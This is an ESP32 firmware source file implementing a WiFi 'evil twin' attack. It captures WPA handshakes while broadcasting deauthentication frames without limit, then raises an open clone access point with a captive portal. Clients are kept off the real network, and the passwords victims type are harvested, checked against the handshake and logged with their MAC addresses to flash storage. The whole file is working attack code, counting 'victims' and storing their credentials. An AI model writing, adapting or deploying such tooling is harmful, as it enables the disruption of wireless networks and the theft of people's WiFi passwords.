#include "eviltwin.h"
#include "config.h"
#include "handshake.h"
#include "net_raw.h"
#include "portal.h"
#include <WiFi.h>
#include "esp_wifi.h"
#include <LittleFS.h>

#define EVIDENCE_FILE "/evidence.log"
#define ET_CAPTURE_TIMEOUT_MS 60000UL
#define EV_MAX 32

static EtPhase s_phase = ET_IDLE;
static String  s_bssid, s_ssid;
static uint8_t s_ch = 1;
static bool    s_capStarted = false;
static bool    s_cleanedUp = false;
static uint32_t s_capUntil = 0;

struct EvRow { uint32_t t; char mac[18]; char pass[64]; uint8_t res; };
static EvRow s_rows[EV_MAX];
static int   s_rowN = 0;

// ---- evidence helpers ----
static const char* resStr(uint8_t r) {
  return r == VERIFY_CORRECT ? "correct" : (r == VERIFY_WRONG ? "wrong" : "unverified");
}

static String maskPass(const char* p) {
  int n = strlen(p);
  String s;
  if (n <= 4) { for (int i = 0; i < n; i++) s += '*'; return s; }
  s += String(p).substring(0, 3);
  for (int i = 0; i < n - 5; i++) s += '*';
  s += String(p).substring(n - 2);
  return s;
}

static String csvField(const char* v) {
  String s(v);
  if (s.indexOf(',') < 0 && s.indexOf('"') < 0 && s.indexOf('\n') < 0) return s;
  s.replace("\"", "\"\"");
  return "\"" + s + "\"";
}

static void addRow(const String& mac, const String& pass, uint8_t res) {
  if (s_rowN < EV_MAX) {
    EvRow& r = s_rows[s_rowN++];
    r.t = millis();
    strlcpy(r.mac, mac.c_str(), sizeof(r.mac));
    strlcpy(r.pass, pass.c_str(), sizeof(r.pass));
    r.res = res;
  }
  // best-effort durable copy (ignored if FS unavailable, e.g. unit tests)
  if (LittleFS.begin(true)) {
    File f = LittleFS.open(EVIDENCE_FILE, FILE_APPEND);
    if (f) { f.printf("%lu\t%s\t%s\t%s\n", (unsigned long)millis(), mac.c_str(), pass.c_str(), resStr(res)); f.close(); }
  }
}

// ---- public API ----
bool etStart(const String& bssid, const String& ssid, uint8_t ch) {
  uint8_t mac[6];
  if (!parseMac(bssid, mac)) return false;
  if (ch == 0 || ch > 14) return false;
  if (ssid.length() == 0 || ssid.length() > 32) return false;
  // Tear down any previous run before starting fresh, so a re-start never
  // leaves the old portal/sniffer/deauth running against overlapping state.
  if (s_phase != ET_IDLE) {
    deauthStop();
    portalStop();
    esp_wifi_set_promiscuous(false);
  }
  s_bssid = bssid;
  s_ssid = ssid;
  s_ch = ch;
  s_capStarted = false;
  s_cleanedUp = false;
  s_phase = ET_CAPTURE;
  hsReset();
  return true;
}

void etHarvest(const String& staMac, const String& pass) {
  VerifyResult r = wpaVerify(pass.c_str(), s_ssid.c_str(), hsGet());
  addRow(staMac, pass, (uint8_t)r);
  if (r == VERIFY_CORRECT) s_phase = ET_FINISH;
}

EtPhase etPhase() { return s_phase; }

void etStop() {
  deauthStop();
  deauthSetInterval(100);                 // restore default rate for standalone deauth
  portalStop();
  esp_wifi_set_promiscuous(false);
  s_phase = ET_IDLE;
}

// ---- JSON / CSV ----
static const char* phaseStr() {
  switch (s_phase) {
    case ET_CAPTURE: return "capture";
    case ET_TWIN:    return "twin";
    case ET_FINISH:  return "finish";
    default:         return "idle";
  }
}

String etStatusJson() {
  String o = "{";
  o += "\"phase\":\"" + String(phaseStr()) + "\",";
  o += "\"ssid\":\"" + s_ssid + "\",";
  o += "\"bssid\":\"" + s_bssid + "\",";
  o += "\"ch\":" + String(s_ch) + ",";
  o += "\"handshake\":" + String(hsHave() ? "true" : "false") + ",";
  o += "\"victims\":" + String(s_rowN) + ",";
  o += "\"running\":" + String(s_phase != ET_IDLE ? "true" : "false");
  o += "}";
  return o;
}

String etEvidenceJson() {
  String o = "{\"handshake\":";
  o += hsHave() ? "true" : "false";
  o += ",\"count\":" + String(s_rowN) + ",\"rows\":[";
  for (int i = 0; i < s_rowN; i++) {
    if (i) o += ",";
    o += "{\"t\":" + String(s_rows[i].t);
    o += ",\"mac\":\"" + String(s_rows[i].mac) + "\"";
    o += ",\"pass\":\"" + maskPass(s_rows[i].pass) + "\"";
    o += ",\"result\":\"" + String(resStr(s_rows[i].res)) + "\"}";
  }
  o += "]}";
  return o;
}

size_t etEvidenceCsv(char* out, size_t cap) {
  String o = "time_ms,sta_mac,password,result\n";
  for (int i = 0; i < s_rowN; i++) {
    o += String(s_rows[i].t) + "," + csvField(s_rows[i].mac) + "," +
         csvField(s_rows[i].pass) + "," + String(resStr(s_rows[i].res)) + "\n";
  }
  size_t n = o.length();
  if (n > cap - 1) n = cap - 1;
  memcpy(out, o.c_str(), n);
  out[n] = 0;
  return n;
}

void etEvidenceClear() {
  s_rowN = 0;
  if (LittleFS.begin(true)) LittleFS.remove(EVIDENCE_FILE);
}

// ---- phase/radio state machine (hardware; exercised in live integration) ----
static void startCapture() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb([](void* buf, wifi_promiscuous_pkt_type_t) {
    auto* p = (wifi_promiscuous_pkt_t*)buf;
    hsFeed(p->payload, p->rx_ctrl.sig_len);
  });
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);
  deauthSetInterval(0);                        // aggressive: no clone yet, force reconnects
  deauthStart(s_bssid, s_ch, "", 0);          // broadcast, no time limit
  s_capUntil = millis() + ET_CAPTURE_TIMEOUT_MS;
}

static void enterTwin() {
  esp_wifi_set_promiscuous(false);
  portalStart(s_ssid, "wifi");                // open clone AP + captive portal
  esp_wifi_set_channel(s_ch, WIFI_SECOND_CHAN_NONE);  // force clone onto target ch
  deauthSetInterval(120);                      // gentle: leave airtime for the clone
  deauthStart(s_bssid, s_ch, "", 0);          // keep clients off the real AP
  s_phase = ET_TWIN;
}

void etTick() {
  if (s_phase == ET_CAPTURE) {
    if (!s_capStarted) { startCapture(); s_capStarted = true; }
    if (hsHave() || (s_capUntil && millis() > s_capUntil)) enterTwin();
  } else if (s_phase == ET_FINISH) {
    if (!s_cleanedUp) { deauthStop(); portalStop(); s_cleanedUp = true; }
  }
}

#ifdef PIO_UNIT_TESTING
void etSetPhaseForTest(EtPhase p) { s_phase = p; }
#endif
